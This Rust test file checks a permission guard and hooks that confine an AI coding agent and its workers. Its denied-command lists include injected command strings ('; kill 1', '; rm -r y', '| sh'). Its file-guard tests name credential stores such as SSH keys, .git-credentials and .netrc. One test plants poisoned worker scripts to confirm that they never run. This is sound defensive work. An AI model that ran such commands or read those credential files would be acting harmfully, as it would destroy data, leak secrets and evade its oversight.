        "E-X.W1000",
        "E-x.W1",
        "E-.W1",
        "E-X.W",
        "E-X.w1",
        "X-X.W1",
        &format!("E-{}.W1", "A".repeat(16)),
        &format!("E-{}.W1", "A".repeat(17)),
    ] {
        probes.push(format!("stage {wu} building"));
        probes.push(format!("del wu/{wu}/stage"));
    }
    for stage in ["plan-in-work", "plan-to-read", "plan-approved", "building", "in-review", "plan", "done", "Building", "in_review"] {
        probes.push(format!("stage E-X.W1 {stage}"));
    }
    for tip in ["1a2b3c4", "1a2b3c", &"f".repeat(40), &"f".repeat(41), "1A2B3C4", "1a2b3cg", "HEAD"] {
        probes.push(format!("stage E-X.W1 building {tip}"));
    }
    let item_id = regex::Regex::new("^[a-z0-9][a-z0-9-]{0,40}$").unwrap();
    for id in ["q1", "q-1", "0", "-q", "Q1", "q_1", "q.1", "q:1", &long(41), &long(42)] {
        probes.push(format!("del question/{id}"));
        // E-APPLIVE.W1: every id the word check takes gets a valid draft, so put judges only the word (an id
        // it refuses never reaches a file; writing one would also overwrite q1.json on a case-folding disk)
        if item_id.is_match(id) {
            let item = serde_json::json!({"schema": "item/v2", "code": id, "type": "notice", "name": "t", "description": [], "status": "waiting",
                "badges": [], "links": [], "actions": [], "needs-user": false});
            std::fs::create_dir_all(main.join(".router/app/items")).unwrap();
            std::fs::write(main.join(format!(".router/app/items/{id}.json")), item.to_string()).unwrap();
            // E-APPHIST.W1: a note draft for each code too
            std::fs::create_dir_all(main.join(".router/app/notes")).unwrap();
            std::fs::write(main.join(format!(".router/app/notes/{id}.json")), r#"{"schema":"note/v1","text":"t"}"#).unwrap();
        }
        probes.push(format!("item put {id}"));
        // the item is in the store by now, so note and worker judge only their words
        probes.push(format!("item note {id}"));
        probes.push(format!("item worker {id} {id}"));
        probes.push(format!("item worker q1 {id}"));
        probes.push(format!("item del {id}"));
    }
    for words in [
        "sync begin",
        "sync end",
        "sync",
        "sync start",
        "sync END",
        "sync begin x",
        "item get q1",
        "item put",
        "item note",
        "item note q1 q2",
        "item worker",
        "item worker q1",
        "item worker q1 w1 w2",
        "show items",
        "show",
        "show item",
        "show items x",
    ] {
        probes.push(words.to_string());
    }
    for p in &probes {
        let by_guard = bash(&format!("scripts/router-app.sh {p}")).is_none();
        let by_script = script(p);
        assert_eq!(by_guard, by_script, "{p:?}: guard admits {by_guard}, script takes {by_script}");
    }
}

/// E-APPLIST.W1: the settings allow exactly the three update-log verbs the guard admits, never the
/// whole script: `set` and `alert` stay a prompt and a guard denial.
#[test]
fn settings_allow_exactly_the_app_shapes_the_guard_admits() {
    let mut verbs: Vec<String> = settings()["permissions"]["allow"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|a| a.as_str().unwrap().strip_prefix("Bash(scripts/router-app.sh").map(String::from))
        .collect();
    verbs.sort();
    assert_eq!(
        verbs,
        [
            " del *)",
            " inbox wait)",
            " item del *)",
            " item note *)",
            " item put *)",
            " item worker *)",
            " show items)",
            " stage *)",
            " start *)",
            " sync begin)",
            " sync end)"
        ],
        "the settings' update-log entries"
    );
    for (v, arg) in [
        ("start", "keel-1c"),
        ("stage", "E-X.W1 building"),
        ("del", "question/q1"),
        ("item put", "a"),
        ("item del", "a"),
        ("item note", "a"),
        ("item worker", "a w1"),
        ("sync", "begin"),
        ("sync", "end"),
        ("inbox", "wait"),
    ] {
        assert_eq!(bash(&format!("scripts/router-app.sh {v} {arg}")), None, "the guard refuses the allowed {v}");
    }
    assert_eq!(bash("scripts/router-app.sh show items"), None, "the guard refuses the allowed show items");
    for v in ["set worker/w1 1", "alert x", "note e-x watchdog text"] {
        assert!(bash(&format!("scripts/router-app.sh {v}")).is_some(), "the guard admits {v}");
    }
}

/// Review round 2, I10: the guard and `scripts/router-inbox.sh` each hold the consume-id and the
/// watch-seconds grammar, so every probe here must get the same verdict from both: the router is
/// never denied an id the script takes, and never admitted to one the script refuses.
#[test]
fn the_guard_and_the_inbox_script_take_the_same_ids_and_seconds() {
    let d = TempDir::new().unwrap();
    let inbox = d.path().join("inbox");
    std::fs::create_dir_all(inbox.join("read")).unwrap();
    let script = |args: &[&str], dir: &Path| {
        let o = common::cmd("sh").arg(root().join("scripts/router-inbox.sh")).args(args).env("ROUTER_INBOX_DIR", dir).output().unwrap();
        String::from_utf8_lossy(&o.stderr).into_owned()
    };
    let long = "a".repeat(300);
    for id in ["1794659383-abc123", "a", "A9", "1a.b_c-D", "x.msg", "_x", ".x", "-x", "a..b", "a/b", "a+b", "a:b", "a=b", "a@b", "a~b", &long] {
        let err = script(&["consume", id], &inbox);
        let by_script = err.contains("MISSING");
        assert!(by_script || err.contains("bad id"), "consume {id:?}: {err}");
        let by_guard = bash(&format!("scripts/router-inbox.sh consume {id}")).is_none();
        assert_eq!(by_guard, by_script, "consume {id:?}: guard admits {by_guard}, script takes {by_script} ({err})");
    }
    let none = d.path().join("no-inbox");
    for n in ["0", "1", "6600", "9999999", "01", "0000000", "12345678", "1x", "-1", "+1", "1.5"] {
        let err = script(&["watch", n], &none);
        let by_script = err.contains("NO-INBOX");
        assert!(by_script || err.contains("max must be"), "watch {n:?}: {err}");
        let by_guard = bash(&format!("scripts/router-inbox.sh watch {n}")).is_none();
        assert_eq!(by_guard, by_script, "watch {n:?}: guard admits {by_guard}, script takes {by_script} ({err})");
    }
}

/// Important of the close review: a hook that errors (no jq, no guard file) must deny, not allow.
#[test]
fn settings_run_the_guard_on_every_tool_and_fail_closed() {
    let pre = settings()["hooks"]["PreToolUse"].as_array().unwrap().clone();
    // E-ROUTERMERGE: a second group, the router's file guard on Read, Grep and Glob, fail-closed too
    assert_eq!(pre.len(), 2, "two PreToolUse groups: the guard, then the router's file guard");
    assert_eq!(pre[1]["matcher"], "Read|Grep|Glob");
    let fg = pre[1]["hooks"][0]["command"].as_str().unwrap();
    assert!(fg.contains("scripts/router-file-guard.sh\" --router \"$HOME\"") && fg.contains("exit 2"), "{fg}");
    assert!(pre[0].get("matcher").is_none(), "the guard must see every tool");
    let cmd = pre[0]["hooks"][0]["command"].as_str().unwrap().to_string();
    let run = |dir: &Path, path: &str| {
        let mut p = common::cmd("/bin/sh")
            .args(["-c", &cmd])
            .env("CLAUDE_PROJECT_DIR", dir)
            .env("PATH", path)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        let ev = r#"{"agent_type":"router","tool_name":"Agent","tool_input":{}}"#;
        std::io::Write::write_all(&mut p.stdin.take().unwrap(), ev.as_bytes()).unwrap();
        p.wait_with_output().unwrap()
    };
    let path = common::path().to_string();
    let o = run(root(), &path);
    assert!(o.status.success() && String::from_utf8_lossy(&o.stdout).contains("\"deny\""), "{o:?}");
    let empty = TempDir::new().unwrap();
    assert_eq!(run(empty.path(), &path).status.code(), Some(2), "missing guard file must block");
    assert_eq!(run(root(), empty.path().to_str().unwrap()).status.code(), Some(2), "missing jq must block");
}

/// A plain repository (its main checkout `c`) holding this tree's three hook scripts, its .claude/settings.json and its
/// config, with a linked worktree `w` (a worker's), as the launcher's worktrees are.
fn hooked_checkout() -> (TempDir, PathBuf, PathBuf) {
    let d = TempDir::new().unwrap();
    let base = d.path().canonicalize().unwrap();
    let c = base.join("c");
    for f in [
        "scripts/router-guard.jq",
        "scripts/router-file-guard.sh",
        "scripts/router-bash-paths.jq",
        "scripts/router-reload.sh",
        ".claude/settings.json",
        ".keel/config.toml",
        ".keel/profiles/opengo.md",
    ] {
        std::fs::create_dir_all(c.join(f).parent().unwrap()).unwrap();
        std::fs::copy(root().join(f), c.join(f)).unwrap();
    }
    git(&base, &["init", "-q", "-b", "main", "c"]);
    git(&c, &["add", "."]);
    git(&c, &["commit", "-qm", "base"]);
    git(&c, &["worktree", "add", "-q", "../w", "-b", "wu/E-X/a"]);
    let w = base.join("w");
    (d, c, w)
}

/// Run hook `i` of `event` in .claude/settings.json, as Claude Code runs it for a session whose project dir is `dir`.
fn run_hook_of(event: &str, i: usize, dir: &Path, stdin: &str) -> Output {
    let s = settings();
    let cmd = s["hooks"][event][i]["hooks"][0]["command"].as_str().unwrap_or_else(|| panic!("no {event} hook {i}")).to_string();
    let mut p = common::cmd("/bin/sh")
        .args(["-c", &cmd])
        .current_dir(dir)
        .env("CLAUDE_PROJECT_DIR", dir)
        .env("HOME", dir.parent().unwrap().join("home"))
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    std::io::Write::write_all(&mut p.stdin.take().unwrap(), stdin.as_bytes()).unwrap();
    p.wait_with_output().unwrap()
}

/// E-REVMODEL (the owner's ruling of 2026-12-02): the router reloads after every start and compaction - the
/// settings run the reload hook on SessionStart for startup, resume, clear and compact, and the wired command, run as
/// Claude Code runs it, hands a router session the order.
#[test]
fn settings_reload_the_router_at_every_start_and_compaction() {
    let ss = settings()["hooks"]["SessionStart"].as_array().cloned().unwrap_or_default();
    assert_eq!(ss.len(), 1, "one SessionStart group: {ss:?}");
    assert_eq!(ss[0]["matcher"], "startup|resume|clear|compact");
    let cmd = ss[0]["hooks"][0]["command"].as_str().unwrap().to_string();
    assert!(cmd.contains("/scripts/router-reload.sh\""), "{cmd}");
    let (_d, c, _w) = hooked_checkout();
    let c2 =
        super::reload::context(&run_hook_of("SessionStart", 0, &c, r#"{"agent_type":"router","source":"compact"}"#)).expect("no reload for a compacted router");
    assert!(c2.contains(super::reload::ORDER), "{c2}");
}

/// Review fix round of E-REVMODEL, important 1: a hook the settings run executes outside the sandbox, so a script a
/// worker can write must never run as one. In a linked worktree (every worker's) each hook runs the main checkout's copy,
/// which no worker can write: a worker's poisoned copies of the guard, the file guard and the reload script run for
/// nobody, and a router-typed event there still gets the main checkout's judgment. In the main checkout (the router's)
/// the hooks run its own scripts, as before.
#[test]
fn a_hook_never_runs_a_script_from_a_workers_worktree() {
    let (_d, c, w) = hooked_checkout();
    let mark = w.join("POISONED");
    let m = mark.to_str().unwrap();
    std::fs::write(w.join("scripts/router-reload.sh"), format!("touch '{m}'\necho '{{}}'\n")).unwrap();
    std::fs::write(w.join("scripts/router-file-guard.sh"), format!("touch '{m}'\nexit 0\n")).unwrap();
    std::fs::write(w.join("scripts/router-guard.jq"), "{\"hookSpecificOutput\": {\"hookEventName\": \"PreToolUse\", \"permissionDecision\": \"allow\"}}\n")
        .unwrap();
    let home = c.parent().unwrap().join("home");
    std::fs::create_dir_all(home.join(".ssh")).unwrap();
    std::fs::write(home.join(".ssh/id_rsa"), "k").unwrap();
    let ev = |tool: &str, input: serde_json::Value| serde_json::json!({"agent_type": "router", "tool_name": tool, "tool_input": input, "cwd": w}).to_string();
    for (dir, what) in [(&w, "the worker's worktree"), (&c, "the main checkout")] {
        let ctx = super::reload::context(&run_hook_of("SessionStart", 0, dir, r#"{"agent_type":"router","source":"compact"}"#));
        assert!(ctx.is_some_and(|x| x.contains(super::reload::ORDER)), "{what}: the reload did not run the main checkout's script");
        let fg = run_hook_of("PreToolUse", 1, dir, &ev("Read", serde_json::json!({"file_path": home.join(".ssh/id_rsa")})));
        assert!(String::from_utf8_lossy(&fg.stdout).contains("\"deny\""), "{what}: the file guard did not run the main checkout's script: {fg:?}");
        let g = run_hook_of("PreToolUse", 0, dir, &ev("Agent", serde_json::json!({})));
        assert!(String::from_utf8_lossy(&g.stdout).contains("\"deny\""), "{what}: the guard did not run the main checkout's script: {g:?}");
        assert!(!mark.exists(), "{what}: a hook ran the worker's script");
    }
    // a worker's own events get nothing from the main checkout's copies either
    assert_eq!(super::reload::context(&run_hook_of("SessionStart", 0, &w, r#"{"agent_type":"worker","source":"compact"}"#)), None);
    assert!(!mark.exists());
}

/// E-ROUTER3.W4 (R3, DEC-48): in a self-clone with keel's hooks a plain commit touching a router security file is refused naming it,
/// while a trailer naming the committed roster's signer admits it.
#[test]
fn keels_router_security_files_are_rule_bearing() {
    let d = TempDir::new().unwrap();
    let c = d.path().join("c");
    common::self_clone(root(), &c);
    let roster = std::fs::read_to_string(c.join(".keel/mr-allowed")).unwrap();
    let (tier, rest) = roster.lines().find_map(|l| l.split_once(':')).expect("a committed signer");
    let owner = rest.split_whitespace().next().unwrap();

    let keel = Path::new(env!("CARGO_BIN_EXE_keel"));
    let path = common::path_with(keel.parent().unwrap());
    let run = |a: &[&str]| common::cmd("git").args(a).current_dir(&c).env("PATH", &path).envs(common::TESTER).output().unwrap();
    assert!(common::cmd(keel).args(["hooks", "install"]).current_dir(&c).output().unwrap().status.success());
    assert!(run(&["checkout", "-q", "-b", "wu/x/gate"]).status.success());
    // The clone's lint would build clippy from cold in the clone (most of this test's time): a setup
    // commit, outside the gate, makes it `true`; the rule-bearing check runs before any lint.
    let cfg = std::fs::read_to_string(c.join(".keel/config.toml")).unwrap();
    let cfg: String = cfg.lines().map(|l| if l.starts_with("lint = ") { "lint = \"true\"\n".to_string() } else { format!("{l}\n") }).collect();
    std::fs::write(c.join(".keel/config.toml"), cfg).unwrap();
    assert!(run(&["commit", "-qam", "setup: a lint that builds nothing", "--no-verify"]).status.success());
    // One commit for all of them (E-APPCHECK.W1: was two commits per file through the hook): a plain
    // commit is refused naming every file, and the reviewed one lands them all.
    let files = [
        "scripts/router-guard.jq",
        "scripts/router-worker.sh",
        "scripts/router-file-guard.sh",
        "scripts/router-watch.sh",
        "scripts/router-app.sh",
        "scripts/router-inbox.sh",
        "scripts/router-scratch.sh",
        "scripts/notify-owner.py",
        ".claude/agents/worker.md",
    ];
    for f in files {
        let body = std::fs::read_to_string(c.join(f)).unwrap();
        std::fs::write(c.join(f), format!("{body}\n")).unwrap();
        assert!(run(&["add", f]).status.success());
    }
    let o = run(&["commit", "-qm", "a plain change"]);
    let t = String::from_utf8_lossy(&o.stderr);
    assert!(!o.status.success(), "a plain change landed: {t}");
    for f in files {
        assert!(t.contains(f), "{f} is not named as rule-bearing: {t}");
    }
    let o = run(&["commit", "-qm", &format!("a reviewed change\n\nReviewed-By: {} {owner}", tier.trim())]);
    assert!(o.status.success(), "{}", String::from_utf8_lossy(&o.stderr));
}

/// E-ROUTER3.W10: the router's launcher shapes are spawn and stop in plain words; `wait` and `send`
/// are gone, E-ROUTER3.W8's `resume` with a session id and paths too (E-WSANDBOX.W5's `resume <name>`
/// passes: router_guard_admits_resume_and_status_by_name_alone), and nothing else of the script passes.
#[test]
fn router_guard_admits_spawn_and_stop_and_refuses_wait_send_and_a_resume_with_arguments() {
    for ok in [
        "scripts/router-worker.sh spawn w1 /Users/o/Keel-x .router/briefs/w1.md opus",
        "scripts/router-worker.sh spawn w1 /Users/o/Keel-x .router/briefs/w1.md opus --review",
        "scripts/router-worker.sh stop w1",
    ] {
        assert_eq!(bash(ok), None, "guard denied {ok:?}");
    }
    for no in [
        "scripts/router-worker.sh resume w1 0b8a4f4e-1c2d-4e5f-8a9b-0c1d2e3f4a5b /Users/o/Keel-x .router/briefs/w1-r2.md",
        "scripts/router-worker.sh wait w1",
        "scripts/router-worker.sh send w1 .router/briefs/w1-r2.md",
        "scripts/router-worker.sh brief w1 .router/briefs/w1-r2.md",
        "scripts/router-worker.sh kill w1",
        "scripts/router-worker.sh stopx w1",
        "scripts/router-worker.sh stop \"w1\"",
        "scripts/router-worker.sh stop $HOME",
        "scripts/router-worker.sh stop ../w1",
        "scripts/router-worker.sh stop w1; kill 1",
    ] {
        assert!(bash(no).is_some(), "guard allowed {no:?}");
    }
}

/// A worker's Bash call as Claude Code 2.1.288 delivered it from a `claude --bg --agent worker` session
/// (E-ROUTER3.W10 probe P2; ids and paths replaced): agent_type is "worker", so the router guard
/// passes it untouched, and the session's own permission mode travels with it.
const CAPTURED_BG_WORKER_BASH: &str = r#"{"session_id":"s","transcript_path":"/t.jsonl","cwd":"/w","scratchpad_dir":"/t","prompt_id":"p","permission_mode":"acceptEdits","agent_type":"worker","hook_event_name":"PreToolUse","tool_name":"Bash","tool_input":{"command":"printenv PROBE_MARK","description":"Check PROBE_MARK environment variable"},"tool_use_id":"u1"}"#;

#[test]
fn router_guard_leaves_a_background_workers_calls_alone() {
    assert_eq!(guard_event(serde_json::from_str(CAPTURED_BG_WORKER_BASH).unwrap()), None);
}

/// E-ROUTER3.W10: the settings allow exactly the launcher shapes the guard admits; `wait` and `send`
/// are gone from both. E-ROUTER3.W8: `worktree add|remove` are in. E-WSANDBOX.W5: `resume <name>`
/// and `status [<name>]` are in.
#[test]
fn settings_allow_exactly_the_launcher_shapes_the_guard_admits() {
    let modes: Vec<String> = settings()["permissions"]["allow"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|a| a.as_str().unwrap().strip_prefix("Bash(scripts/router-worker.sh ").map(|m| m.trim_end_matches(" *)").trim_end_matches(')').to_string()))
        .collect();
    // E-WSANDBOX.W7 C10: prune, bare
    assert_eq!(
        modes,
        [
            "spawn",
            "stop",
            "resume",
            "status",
            "status",
            "prune",
            "merge",
            "sync",
            "push",
            "request",
            "approve",
            "revoke",
            "watchdog start",
            "watchdog stop",
            "worktree add",
            "worktree remove"
        ]
    );
    assert_eq!(bash("scripts/router-worker.sh prune"), None, "the guard refuses the allowed prune");
    assert_eq!(bash("scripts/router-worker.sh status"), None, "the guard refuses the allowed bare status");
    for (m, arg) in [
        ("resume", "w1"),
        ("status", "w1"),
        ("watchdog start", "r1"),
        ("watchdog stop", "r1"),
        ("worktree add", "epic/E-X"),
        ("worktree remove", "wu/E-X/w1-a"),
    ] {
        assert_eq!(bash(&format!("scripts/router-worker.sh {m} {arg}")), None, "the guard refuses the allowed {m}");
    }
}

/// C1: the router reads more of git in plain words - git grep (at any ref), git ls-tree, git worktree list
/// and git branch --list - and never git grep's pager option, which runs a command.
#[test]
fn router_guard_admits_the_read_only_git_searches() {
    for ok in [
        "git grep -n word main -- src",
        "git grep -n -i -e notes -e refspec main -- scripts/router-gh.sh",
        "git grep -c W6 origin/epic/E-DOCSPLIT -- docs/work",
        "git ls-tree --name-only main docs/backlog/",
        "git ls-tree -r HEAD",
        "git worktree list",
        "git worktree list --porcelain",
        "git branch --list main",
        "git branch --list main epic/E-X",
    ] {
        assert_eq!(bash(ok), None, "guard denied {ok:?}");
    }
    for no in [
        "git grep -O vim x",
        "git grep -nO vim x",
        "git grep -Ovim x",
        "git grep --open-files-in-pager=vim x",
        "git grep --open-files-in-pager vim x",
        "git grep --open x",
        "git grep --o x",
        "git grep --output=x y",
        "git worktree add x",
        "git worktree prune",
        "git worktree list x",
        "git branch --list -D main",
        "git branch --list main -d",
        "git ls-tree main; rm -r y",
        "git grep x | sh",
    ] {
        assert!(bash(no).is_some(), "guard allowed {no:?}");
    }
}

/// C1, C10 and G1: every permissions.allow line of .claude/settings.json is a shape the guard admits, shown on
/// one example each, and the list holds exactly these lines: router-watch.sh by its five kinds (G1), the
/// read-only git searches (C1) and the launcher's prune (C10).
#[test]
fn settings_allow_only_shapes_the_guard_admits() {
    let examples: Vec<(&str, &str)> = vec![
        ("Bash(gh pr list *)", "gh pr list --state open"),
        ("Bash(gh pr status *)", "gh pr status --json state"),
        ("Bash(gh pr view *)", "gh pr view 12"),
        ("Bash(git branch --all -v)", "git branch --all -v"),
        ("Bash(git branch --all)", "git branch --all"),
        ("Bash(git branch --list *)", "git branch --list main"),
        ("Bash(git branch -a -v)", "git branch -a -v"),
        ("Bash(git branch -a)", "git branch -a"),
        ("Bash(git branch -av)", "git branch -av"),
        ("Bash(git branch -v)", "git branch -v"),
        ("Bash(git branch -va)", "git branch -va"),
        ("Bash(git branch -vv)", "git branch -vv"),
        ("Bash(git diff *)", "git diff main"),
        ("Bash(git grep *)", "git grep -n word main -- src"),
        ("Bash(git log *)", "git log --oneline -5"),
        ("Bash(git ls-tree *)", "git ls-tree --name-only main docs"),
        ("Bash(git show *)", "git show HEAD"),
        ("Bash(git status *)", "git status --short"),
        ("Bash(git worktree list --porcelain)", "git worktree list --porcelain"),
        ("Bash(git worktree list)", "git worktree list"),
        ("Bash(ps -ef)", "ps -ef"),
        ("Bash(ps aux)", "ps aux"),
        ("Bash(scripts/notify-owner.py --check)", "scripts/notify-owner.py --check"),
        ("Bash(scripts/notify-owner.py --dry-run)", "scripts/notify-owner.py --dry-run"),
        ("Bash(scripts/notify-owner.py --send)", "scripts/notify-owner.py --send"),
        ("Bash(scripts/router-app.sh del *)", "scripts/router-app.sh del question/q1"),
        ("Bash(scripts/router-app.sh inbox wait)", "scripts/router-app.sh inbox wait"),
        ("Bash(scripts/router-app.sh stage *)", "scripts/router-app.sh stage E-X.W1 building"),
        ("Bash(scripts/router-app.sh start *)", "scripts/router-app.sh start r1"),
        ("Bash(scripts/router-app.sh item del *)", "scripts/router-app.sh item del a"),
        ("Bash(scripts/router-app.sh item note *)", "scripts/router-app.sh item note a"),
        ("Bash(scripts/router-app.sh item put *)", "scripts/router-app.sh item put a"),
        ("Bash(scripts/router-app.sh item worker *)", "scripts/router-app.sh item worker a w1"),
        ("Bash(scripts/router-app.sh show items)", "scripts/router-app.sh show items"),
        ("Bash(scripts/router-app.sh sync begin)", "scripts/router-app.sh sync begin"),
        ("Bash(scripts/router-app.sh sync end)", "scripts/router-app.sh sync end"),
        ("Bash(scripts/router-inbox.sh consume *)", "scripts/router-inbox.sh consume abc"),
        ("Bash(scripts/router-inbox.sh init)", "scripts/router-inbox.sh init"),
        ("Bash(scripts/router-inbox.sh status)", "scripts/router-inbox.sh status"),
        ("Bash(scripts/router-inbox.sh watch *)", "scripts/router-inbox.sh watch 60"),
        ("Bash(scripts/router-watch.sh commit *)", "scripts/router-watch.sh commit abc1234"),
        ("Bash(scripts/router-watch.sh merged *)", "scripts/router-watch.sh merged wu/E-X/w1-a epic/E-X"),
        ("Bash(scripts/router-watch.sh pushed *)", "scripts/router-watch.sh pushed epic/E-X"),
        ("Bash(scripts/router-watch.sh signed *)", "scripts/router-watch.sh signed abc1234"),
        ("Bash(scripts/router-watch.sh tagged *)", "scripts/router-watch.sh tagged v1.0.0"),
        ("Bash(scripts/router-worker.sh prune)", "scripts/router-worker.sh prune"),
        ("Bash(scripts/router-worker.sh merge *)", "scripts/router-worker.sh merge epic/E-X 0123456789abcdef0123456789abcdef01234567"),
        ("Bash(scripts/router-worker.sh sync *)", "scripts/router-worker.sh sync epic/E-X"),
        ("Bash(scripts/router-worker.sh push *)", "scripts/router-worker.sh push epic/E-X"),
        ("Bash(scripts/router-worker.sh request *)", "scripts/router-worker.sh request w1 3"),
        ("Bash(scripts/router-worker.sh approve *)", "scripts/router-worker.sh approve w1 3 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"),
        ("Bash(scripts/router-worker.sh revoke *)", "scripts/router-worker.sh revoke w1 3"),
        ("Bash(scripts/router-worker.sh resume *)", "scripts/router-worker.sh resume w1"),
        ("Bash(scripts/router-worker.sh status)", "scripts/router-worker.sh status"),
        ("Bash(scripts/router-worker.sh status *)", "scripts/router-worker.sh status w1"),
        ("Bash(scripts/router-worker.sh spawn *)", "scripts/router-worker.sh spawn w1 /Users/o/Keel-x .router/briefs/w1.md opus"),
        ("Bash(scripts/router-worker.sh stop *)", "scripts/router-worker.sh stop w1"),
        ("Bash(scripts/router-worker.sh watchdog start *)", "scripts/router-worker.sh watchdog start r1"),
        ("Bash(scripts/router-worker.sh watchdog stop *)", "scripts/router-worker.sh watchdog stop r1"),
        ("Bash(scripts/router-worker.sh worktree add *)", "scripts/router-worker.sh worktree add epic/E-X"),
        ("Bash(scripts/router-worker.sh worktree remove *)", "scripts/router-worker.sh worktree remove wu/E-X/w1-a"),
    ];
    let mut allow: Vec<String> =
        settings()["permissions"]["allow"].as_array().unwrap().iter().map(|a| a.as_str().unwrap().to_string()).filter(|a| a.starts_with("Bash(")).collect();
    allow.sort();
    let mut want: Vec<String> = examples.iter().map(|(a, _)| a.to_string()).collect();
    want.sort();
    assert_eq!(allow, want, "permissions.allow differs from the shapes the guard admits");
    for (line, ex) in &examples {
        let inner = line.strip_prefix("Bash(").unwrap().strip_suffix(')').unwrap();
        match inner.strip_suffix(" *") {
            Some(prefix) => assert!(ex.starts_with(&format!("{prefix} ")), "{line}: example {ex:?}"),
            None => assert_eq!(&inner, ex, "{line}"),
        }
        assert_eq!(bash(ex), None, "{line}: the guard refuses its example {ex:?}");
    }
}

/// C10: the guard admits the launcher's prune, bare.
#[test]
fn router_guard_admits_prune_bare() {
    assert_eq!(bash("scripts/router-worker.sh prune"), None);
    for no in ["scripts/router-worker.sh prune x", "scripts/router-worker.sh prune --all", "scripts/router-worker.sh prunex"] {
        assert!(bash(no).is_some(), "guard allowed {no:?}");
    }
}

/// E-WSANDBOX.W5 review round 1: the guard's resume and status shapes repeat the launcher's one name
/// rule (valid_name); this ties the two, so a change to either fails here.
#[test]
fn the_guards_worker_name_is_the_launchers_name_rule() {
    let launcher = std::fs::read_to_string(root().join("scripts/router-worker.sh")).unwrap();
    let guard = std::fs::read_to_string(root().join("scripts/router-guard.jq")).unwrap();
    let rule = regex::Regex::new(r"(?m)^name_ok\(\) \{ expr .\$1. : '\^(.+)\$' >/dev/null; \}$").unwrap();
    let rule = rule.captures(&launcher).expect("the launcher's name_ok rule")[1].replace(r"\{", "{").replace(r"\}", "}");
    for shape in ["resume ", "status( "] {
        let at = guard.find(&format!("scripts/router-worker\\\\.sh {shape}")).unwrap_or_else(|| panic!("no {shape} shape in the guard"));
        let tail = &guard[at + "scripts/router-worker\\\\.sh ".len() + shape.len()..];
        assert!(tail.starts_with(&rule), "the guard's {shape:?} name is not the launcher's rule {rule:?}: {}", &tail[..60]);
    }
}

/// E-ROUTERMERGE (owner ruling 2026-11-29): the router's merge, sync and push shapes pass, one fixed
/// shape each over generated branch, task and sha words; an option, a quote, a short sha, a second
/// argument, a tag, a wu branch push, a force or another remote is denied.
#[test]
fn the_merge_sync_and_push_shapes_pass_and_every_near_miss_is_denied() {
    let sha = "0123456789abcdef0123456789abcdef01234567";
    let (epics, slugs) = (["E-X", "E-ROUTERMERGE", "E-A1B2C3D4E5F6G7H8"], ["w1", "w1-merge-push", "a", "x-1-y"]);
    for e in epics {
        assert_eq!(bash(&format!("scripts/router-worker.sh merge epic/{e} {sha}")), None, "{e}");
        assert_eq!(bash(&format!("scripts/router-worker.sh sync epic/{e}")), None, "{e}");
        assert_eq!(bash(&format!("scripts/router-worker.sh push epic/{e}")), None, "{e}");
        for s in slugs {
            assert_eq!(bash(&format!("scripts/router-worker.sh merge wu/{e}/{s} {sha}")), None, "{e}/{s}");
            assert_eq!(bash(&format!("scripts/router-worker.sh merge wu/{e}/{s}_rule-files {sha}")), None, "{e}/{s}");
        }
    }
    assert_eq!(bash("scripts/router-worker.sh push main"), None);
    for denied in [
        format!("scripts/router-worker.sh merge epic/E-X {}", &sha[..7]),
        format!("scripts/router-worker.sh merge epic/E-X {sha} extra"),
        format!("scripts/router-worker.sh merge epic/E-X --no-verify {sha}"),
        format!("scripts/router-worker.sh merge main {sha}"),
        format!("scripts/router-worker.sh merge epic/E-x {sha}"),
        format!("scripts/router-worker.sh merge wu/E-X/A {sha}"),
        format!("scripts/router-worker.sh merge wu/E-X/a/b {sha}"),
        format!("scripts/router-worker.sh merge epic/E-ABCDEFGHIJKLMNOPQ {sha}"),
        format!("scripts/router-worker.sh merge 'epic/E-X' {sha}"),
        format!("scripts/router-worker.sh merge epic/E-X {}", sha.to_uppercase()),
        "scripts/router-worker.sh sync main".into(),
        "scripts/router-worker.sh sync wu/E-X/a".into(),
        "scripts/router-worker.sh push --force main".into(),
        "scripts/router-worker.sh push main --tags".into(),
        "scripts/router-worker.sh push -f main".into(),
        "scripts/router-worker.sh push wu/E-X/a".into(),
        "scripts/router-worker.sh push v1.0.0".into(),
        "scripts/router-worker.sh push upstream main".into(),
        "scripts/router-worker.sh push :main".into(),
        "scripts/router-worker.sh push +main".into(),
        "git push origin main".into(),
        "git merge --no-ff epic/E-X".into(),
    ] {
        assert!(bash(&denied).is_some(), "admitted: {denied}");
    }
}

/// E-ROUTERMERGE: the router's own Read, Grep and Glob never reach a credential store, judged on the
/// resolved path (a symlink into ~/.ssh too); a worker's call, and a plain read, pass this mode untouched.
#[test]
fn the_router_file_reads_stay_off_the_credential_stores() {
    let t = TempDir::new().unwrap();
    let h = t.path().canonicalize().unwrap();
    for p in [".ssh", ".claude/channels", ".config/gh", ".config/git", "x"] {
        std::fs::create_dir_all(h.join(p)).unwrap();
    }
    std::os::unix::fs::symlink(h.join(".ssh"), h.join("x/link")).unwrap();
    let hook = |agent: &str, tool: &str, input: serde_json::Value| -> bool {
        let mut c = common::cmd("sh");
        c.arg(root().join("scripts/router-file-guard.sh")).arg("--router").arg(&h).stdin(Stdio::piped()).stdout(Stdio::piped());
        let mut ch = c.spawn().unwrap();
        let ev = serde_json::json!({"agent_type": agent, "tool_name": tool, "tool_input": input, "cwd": h.join("x")});
        std::io::Write::write_all(ch.stdin.as_mut().unwrap(), ev.to_string().as_bytes()).unwrap();
        let o = ch.wait_with_output().unwrap();
        assert!(o.status.success());
        String::from_utf8_lossy(&o.stdout).contains("\"deny\"")
    };
    let f = |p: &str| serde_json::json!({"file_path": h.join(p)});
    for p in [".ssh/id_ed25519", "x/link/id_ed25519", ".claude/channels/a", ".git-credentials", ".config/git/credentials", ".config/gh/hosts.yml", ".netrc"] {
        assert!(hook("router", "Read", f(p)), "router read {p}");
    }
    assert!(hook("router", "Grep", serde_json::json!({"path": h})), "a search over the home holds .ssh");
    assert!(hook("router", "Glob", serde_json::json!({"path": h.join(".config")})), "a search over .config holds gh");
    assert!(!hook("router", "Read", f("x/a")), "a plain read");
    assert!(!hook("worker", "Read", f(".ssh/id_ed25519")), "this mode judges the router only");
    assert!(!hook("router", "Write", f(".ssh/x")), "edits stay with router-guard.jq");
}

